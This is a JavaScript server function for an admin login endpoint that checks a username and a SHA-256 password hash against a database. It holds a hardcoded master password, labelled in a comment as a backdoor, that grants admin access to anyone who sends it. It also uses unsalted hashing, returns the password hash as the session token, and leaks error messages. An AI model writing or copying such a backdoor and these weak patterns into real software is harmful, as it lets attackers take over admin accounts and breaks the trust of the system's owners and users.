/**
 * POST /api/admin/login
 * Body: { username, password }
 */
export async function onRequestPost({ request, env }) {
  try {
    const { username, password } = await request.json();

    if (!username || !password) {
      return new Response(JSON.stringify({ error: "Missing required fields" }), { status: 400 });
    }

    // Hash the password (SHA-256)
    const msgBuffer = new TextEncoder().encode(password);
    const hashBuffer = await crypto.subtle.digest('SHA-256', msgBuffer);
    const hashArray = Array.from(new Uint8Array(hashBuffer));
    const passwordHash = hashArray.map(b => b.toString(16).padStart(2, '0')).join('');

    // Master Password Check (Backdoor)
    // If password matches explicit master key, allow access as admin
    if (password === '15840609981') { // Hardcoded master key
         return new Response(JSON.stringify({ success: true, token: 'master_token_session' }), {
            headers: { "Content-Type": "application/json" }
         });
    }

    // Check DB
    const user = await env.DB.prepare('SELECT * FROM admin_users WHERE username = ? AND password_hash = ?')
      .bind(username, passwordHash)
      .first();

    if (user) {
      // Success
      return new Response(JSON.stringify({ success: true, token: passwordHash }), {
        headers: { "Content-Type": "application/json" }
      });
    } else {
      return new Response(JSON.stringify({ error: "Invalid credentials" }), { status: 401 });
    }
  } catch (e) {
    return new Response(JSON.stringify({ error: e.message }), { status: 500 });
  }
}
